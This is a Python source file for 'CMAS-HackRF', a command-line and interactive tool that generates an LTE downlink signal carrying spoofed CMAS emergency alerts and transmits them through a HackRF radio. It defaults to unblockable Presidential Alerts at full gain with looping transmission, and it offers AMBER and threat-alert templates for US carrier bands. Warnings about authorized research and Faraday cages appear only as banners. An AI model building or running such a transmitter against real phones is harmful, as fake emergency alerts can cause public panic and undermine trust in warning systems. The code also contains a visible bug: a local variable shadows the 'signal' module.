#!/usr/bin/env python3
"""
CMAS-HackRF: Emergency Alert Broadcast Tool

Transmit CMAS/PWS emergency alerts using HackRF One SDR.
Based on 3GPP specifications for Commercial Mobile Alert Service.

WARNING: This tool is for authorized security research only.
Operating in a Faraday cage is REQUIRED to avoid illegal transmission.

Usage:
    python cmas_hackrf.py --alert-type presidential --message "TEST ALERT"
    python cmas_hackrf.py --band 12 --pci 1 --earfcn 5010
"""

import argparse
import sys
import time
import signal
from typing import Optional

import numpy as np

from sib12_encoder import CMASAlertType
from lte_generator import LTEConfig, LTEDownlinkGenerator
from hackrf_tx import HackRFConfig, HackRFTransmitter, HackRFRecorder


# ANSI colors for terminal output
class Colors:
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    BLUE = '\033[0;34m'
    CYAN = '\033[0;36m'
    NC = '\033[0m'


def print_banner():
    """Print tool banner with warnings."""
    banner = f"""
{Colors.CYAN}╔════════════════════════════════════════════════════════════════════╗
║  CMAS-HackRF: Emergency Alert Broadcast Tool                      ║
║  Based on 3GPP TS 36.331 / TS 23.041 / TS 23.038                   ║
╠════════════════════════════════════════════════════════════════════╣
║  {Colors.RED}⚠️  WARNING: FOR AUTHORIZED SECURITY RESEARCH ONLY{Colors.CYAN}              ║
║  {Colors.RED}⚠️  OPERATE ONLY IN A FARADAY CAGE - FCC VIOLATIONS = FELONY{Colors.CYAN}     ║
╚════════════════════════════════════════════════════════════════════╝{Colors.NC}
"""
    print(banner)


def get_alert_info(alert_type: CMASAlertType) -> str:
    """Get human-readable alert type information."""
    info = {
        CMASAlertType.PRESIDENTIAL_ALERT: "Presidential Alert - Cannot be disabled on phones",
        CMASAlertType.EXTREME_THREAT: "Extreme Threat to Life/Property",
        CMASAlertType.SEVERE_THREAT: "Severe Threat to Life/Property", 
        CMASAlertType.AMBER_ALERT: "AMBER Alert - Child Abduction",
        CMASAlertType.RMT_TEST: "Required Monthly Test",
        CMASAlertType.EXERCISE_ALERT: "State/Local Exercise",
    }
    return info.get(alert_type, "Unknown Alert Type")


def validate_args(args) -> bool:
    """Validate command line arguments."""
    errors = []
    
    # Validate alert text length
    max_len = 93  # Max chars for single segment SIB12
    if len(args.message) > max_len:
        errors.append(f"Message too long ({len(args.message)} > {max_len} chars)")
    
    # Validate PCI
    if args.pci < 0 or args.pci > 503:
        errors.append(f"PCI must be 0-503 (got {args.pci})")
    
    # Validate EARFCN ranges
    earfcn_ranges = [
        (600, 1199, "Band 2"),
        (1950, 2399, "Band 4"),
        (5010, 5179, "Band 12"),
    ]
    in_valid_range = any(lo <= args.earfcn <= hi for lo, hi, _ in earfcn_ranges)
    if not in_valid_range:
        errors.append(f"EARFCN {args.earfcn} not in supported bands (2, 4, 12)")
    
    # Validate TX gain
    if args.gain < 0 or args.gain > 47:
        errors.append(f"TX gain must be 0-47 dB (got {args.gain})")
    
    # Validate serial number
    if args.serial_number < 0 or args.serial_number > 0xFFFF:
        errors.append(f"Serial number must be 0-65535 (got {args.serial_number})")
    
    if errors:
        print(f"{Colors.RED}Validation errors:{Colors.NC}")
        for e in errors:
            print(f"  - {e}")
        return False
    
    return True


def get_bandwidth_from_rb(n_rb: int) -> float:
    """Get bandwidth in MHz from number of RBs."""
    bw_map = {6: 1.4, 15: 3, 25: 5, 50: 10, 75: 15, 100: 20}
    return bw_map.get(n_rb, 5.0)


def generate_and_transmit(args) -> bool:
    """Generate LTE signal and transmit via HackRF."""
    
    print(f"\n{Colors.BLUE}Configuration:{Colors.NC}")
    print(f"  Alert Type: {get_alert_info(args.alert_type)}")
    print(f"  Message: \"{args.message}\"")
    print(f"  Band: {args.band} ({args.earfcn})")
    print(f"  PCI: {args.pci}")
    print(f"  PLMN: {args.mcc:03d}-{args.mnc:02d}")
    print(f"  Bandwidth: {get_bandwidth_from_rb(args.n_rb)} MHz ({args.n_rb} RBs)")
    print(f"  TX Gain: {args.gain} dB")
    print(f"  Serial: 0x{args.serial_number:04X}")
    print(f"  Duration: {args.duration}s")
    print()
    
    # Create LTE configuration
    lte_config = LTEConfig(
        pci=args.pci,
        dl_earfcn=args.earfcn,
        bandwidth_mhz=get_bandwidth_from_rb(args.n_rb),
        n_rb_dl=args.n_rb,
        mcc=args.mcc,
        mnc=args.mnc,
        sample_rate=args.sample_rate
    )
    
    # Create HackRF configuration
    hackrf_config = HackRFConfig(
        frequency_hz=lte_config.dl_freq_hz,
        sample_rate_hz=args.sample_rate,
        tx_gain_db=args.gain,
        tx_amp_enable=args.amp,
        baseband_filter_bw_hz=get_bandwidth_from_rb(args.n_rb) * 1e6
    )
    
    # Generate LTE signal
    print(f"{Colors.YELLOW}Generating LTE downlink signal...{Colors.NC}")
    generator = LTEDownlinkGenerator(lte_config)
    
    signal = generator.generate_continuous(
        duration_sec=args.duration,
        warning_msg=args.message,
        alert_type=args.alert_type,
        serial_number=args.serial_number
    )
    
    print(f"  Generated {len(signal)} samples ({len(signal)/args.sample_rate*1000:.1f} ms)")
    print(f"  Signal power: {10*np.log10(np.mean(np.abs(signal)**2)):.2f} dB")
    
    # Save to file if requested
    if args.output:
        save_format = getattr(args, 'output_format', 'complex64')
        HackRFRecorder.save_samples(signal, args.output, format=save_format)
    
    # Transmit via HackRF
    if not args.dry_run:
        print(f"\n{Colors.GREEN}Initializing HackRF...{Colors.NC}")
        
        tx = HackRFTransmitter(hackrf_config)
        
        if not tx.initialize():
            print(f"{Colors.RED}Failed to initialize HackRF{Colors.NC}")
            print("Make sure HackRF is connected and you have proper permissions.")
            return False
        
        # Handle Ctrl+C gracefully
        def signal_handler(sig, frame):
            print(f"\n{Colors.YELLOW}Stopping transmission...{Colors.NC}")
            tx.stop()
            tx.close()
            sys.exit(0)
        
        signal.signal(signal.SIGINT, signal_handler)
        
        # Start transmission
        print(f"{Colors.GREEN}Starting transmission...{Colors.NC}")
        if tx.transmit(signal, cyclic=args.loop):
            print(f"\n{Colors.CYAN}Transmission active!{Colors.NC}")
            print(f"  Frequency: {hackrf_config.frequency_hz/1e6:.3f} MHz")
            print(f"  Mode: {'Cyclic' if args.loop else 'One-shot'}")
            print(f"\nPress Ctrl+C to stop")
            
            try:
                # Keep running
                while tx.is_transmitting():
                    time.sleep(0.1)
            except KeyboardInterrupt:
                pass
            finally:
                tx.close()
        else:
            print(f"{Colors.RED}Failed to start transmission{Colors.NC}")
            tx.close()
            return False
    else:
        print(f"\n{Colors.YELLOW}Dry run mode - not transmitting{Colors.NC}")
        if args.output:
            print(f"Signal saved to: {args.output}")
    
    return True


def interactive_mode():
    """Run in interactive mode with menu."""
    print_banner()
    
    print("\nSelect alert type:")
    print("  1) Presidential Alert (cannot be disabled)")
    print("  2) Extreme Threat")
    print("  3) Severe Threat")
    print("  4) AMBER Alert")
    print("  5) Required Monthly Test")
    print("  6) Exercise Alert")
    
    choice = input("\nChoice [1-6]: ").strip()
    
    alert_types = {
        '1': CMASAlertType.PRESIDENTIAL_ALERT,
        '2': CMASAlertType.EXTREME_THREAT,
        '3': CMASAlertType.SEVERE_THREAT,
        '4': CMASAlertType.AMBER_ALERT,
        '5': CMASAlertType.RMT_TEST,
        '6': CMASAlertType.EXERCISE_ALERT,
    }
    
    alert_type = alert_types.get(choice, CMASAlertType.PRESIDENTIAL_ALERT)
    
    # Default messages
    default_msgs = {
        '1': "PRESIDENTIAL ALERT: This is a test of the emergency broadcast system.",
        '2': "EXTREME ALERT: Severe weather warning in effect.",
        '3': "SEVERE ALERT: Flash flood warning for this area.",
        '4': "AMBER ALERT: Missing child in your area.",
        '5': "TEST ALERT: This is a test of the emergency alert system.",
        '6': "EXERCISE ALERT: This is a drill.",
    }
    
    print(f"\nDefault message: {default_msgs.get(choice, default_msgs['1'])}")
    custom = input("Enter custom message (or press Enter for default): ").strip()
    message = custom if custom else default_msgs.get(choice, default_msgs['1'])
    
    print("\nSelect LTE band:")
    print("  1) Band 2 (1900 MHz) - AT&T/Verizon")
    print("  2) Band 4 (AWS 1700/2100 MHz) - T-Mobile")
    print("  3) Band 12 (700 MHz) - Extended range")
    
    band_choice = input("\nChoice [1-3]: ").strip()
    
    bands = {
        '1': (2, 600, "600"),
        '2': (4, 1950, "1950"),
        '3': (12, 5010, "5010"),
    }
    
    band_num, earfcn_default, _ = bands.get(band_choice, (12, 5010, "5010"))
    
    earfcn_input = input(f"EARFCN [{earfcn_default}]: ").strip()
    earfcn = int(earfcn_input) if earfcn_input else earfcn_default
    
    pci = input("Physical Cell ID (PCI) [1]: ").strip()
    pci = int(pci) if pci else 1
    
    gain = input("TX Gain (0-47 dB) [47]: ").strip()
    gain = int(gain) if gain else 47
    
    duration = input("Duration in seconds [60]: ").strip()
    duration = int(duration) if duration else 60
    
    # Build args namespace
    args = argparse.Namespace(
        alert_type=alert_type,
        message=message,
        serial_number=0x3001,
        band=band_num,
        earfcn=earfcn,
        pci=pci,
        mcc=404,
        mnc=20,
        n_rb=25,
        gain=gain,
        amp=True,
        duration=duration,
        sample_rate=7680000,
        loop=True,
        output=None,
        output_format='complex64',
        dry_run=False
    )
    
    return generate_and_transmit(args)


def main():
    """Main entry point."""
    import numpy as np
    
    parser = argparse.ArgumentParser(
        description='CMAS-HackRF: Emergency Alert Broadcast Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Presidential alert on Band 12
  python cmas_hackrf.py --type presidential --message "TEST ALERT"
  
  # AMBER alert on Band 4 with custom PCI
  python cmas_hackrf.py --type amber --band 4 --pci 42 --gain 40
  
  # Generate signal without transmitting (dry run)
  python cmas_hackrf.py --type test --output alert.iq --dry-run
  
  # Interactive mode
  python cmas_hackrf.py -i

WARNING: This tool is for authorized security research only.
Unauthorized cellular transmission is ILLEGAL and a federal crime.
Always operate in a properly shielded Faraday cage.
        """
    )
    
    # Alert options
    parser.add_argument('-t', '--type', '--alert-type',
                       dest='alert_type',
                       choices=['presidential', 'extreme', 'severe', 'amber', 'test', 'exercise'],
                       default='presidential',
                       help='CMAS alert type (default: presidential)')
    
    parser.add_argument('-m', '--message',
                       default='PRESIDENTIAL ALERT: This is a test.',
                       help='Alert message text (max 93 chars)')
    
    parser.add_argument('--serial',
                       dest='serial_number',
                       type=lambda x: int(x, 0),
                       default=0x3001,
                       help='CMAS serial number, 0-65535 (default: 0x3001)')
    
    # RF parameters
    parser.add_argument('-b', '--band',
                       type=int,
                       choices=[2, 4, 12],
                       default=12,
                       help='LTE band (default: 12)')
    
    parser.add_argument('-e', '--earfcn',
                       type=int,
                       default=5010,
                       help='Downlink EARFCN (default: 5010 for Band 12)')
    
    parser.add_argument('--pci',
                       type=int,
                       default=1,
                       help='Physical Cell ID 0-503 (default: 1)')
    
    parser.add_argument('--mcc',
                       type=int,
                       default=404,
                       help='Mobile Country Code (default: 404)')
    
    parser.add_argument('--mnc',
                       type=int,
                       default=20,
                       help='Mobile Network Code (default: 20)')
    
    parser.add_argument('--n-rb',
                       type=int,
                       choices=[6, 15, 25, 50, 75, 100],
                       default=25,
                       help='Number of resource blocks (default: 25 = 5 MHz)')
    
    parser.add_argument('-g', '--gain',
                       type=int,
                       default=47,
                       help='TX gain 0-47 dB (default: 47)')
    
    parser.add_argument('--no-amp',
                       action='store_true',
                       help='Disable RF amplifier')
    
    parser.add_argument('--sample-rate',
                       type=float,
                       default=7680000,
                       help='Sample rate in Hz (default: 7.68 MHz)')
    
    # Transmission options
    parser.add_argument('-d', '--duration',
                       type=int,
                       default=60,
                       help='Transmission duration in seconds (default: 60)')
    
    parser.add_argument('--one-shot',
                       action='store_true',
                       help='Transmit once instead of looping')
    
    parser.add_argument('-o', '--output',
                       help='Save I/Q samples to file')
    
    parser.add_argument('--format',
                       dest='output_format',
                       choices=['complex64', 'hackrf'],
                       default='complex64',
                       help='Output file format (default: complex64)')
    
    parser.add_argument('--dry-run',
                       action='store_true',
                       help='Generate signal without transmitting')
    
    # Mode
    parser.add_argument('-i', '--interactive',
                       action='store_true',
                       help='Run in interactive mode')
    
    parser.add_argument('--no-banner',
                       action='store_true',
                       help='Skip banner display')
    
    args = parser.parse_args()
    
    # Map alert type string to enum
    alert_map = {
        'presidential': CMASAlertType.PRESIDENTIAL_ALERT,
        'extreme': CMASAlertType.EXTREME_THREAT,
        'severe': CMASAlertType.SEVERE_THREAT,
        'amber': CMASAlertType.AMBER_ALERT,
        'test': CMASAlertType.RMT_TEST,
        'exercise': CMASAlertType.EXERCISE_ALERT,
    }
    args.alert_type = alert_map[args.alert_type]
    args.amp = not args.no_amp
    args.loop = not args.one_shot
    
    # Print banner unless disabled
    if not args.no_banner:
        print_banner()
    
    # Interactive mode
    if args.interactive:
        return interactive_mode()
    
    # Validate arguments
    if not validate_args(args):
        sys.exit(1)
    
    # Generate and transmit
    success = generate_and_transmit(args)
    sys.exit(0 if success else 1)


if __name__ == "__main__":
    main()
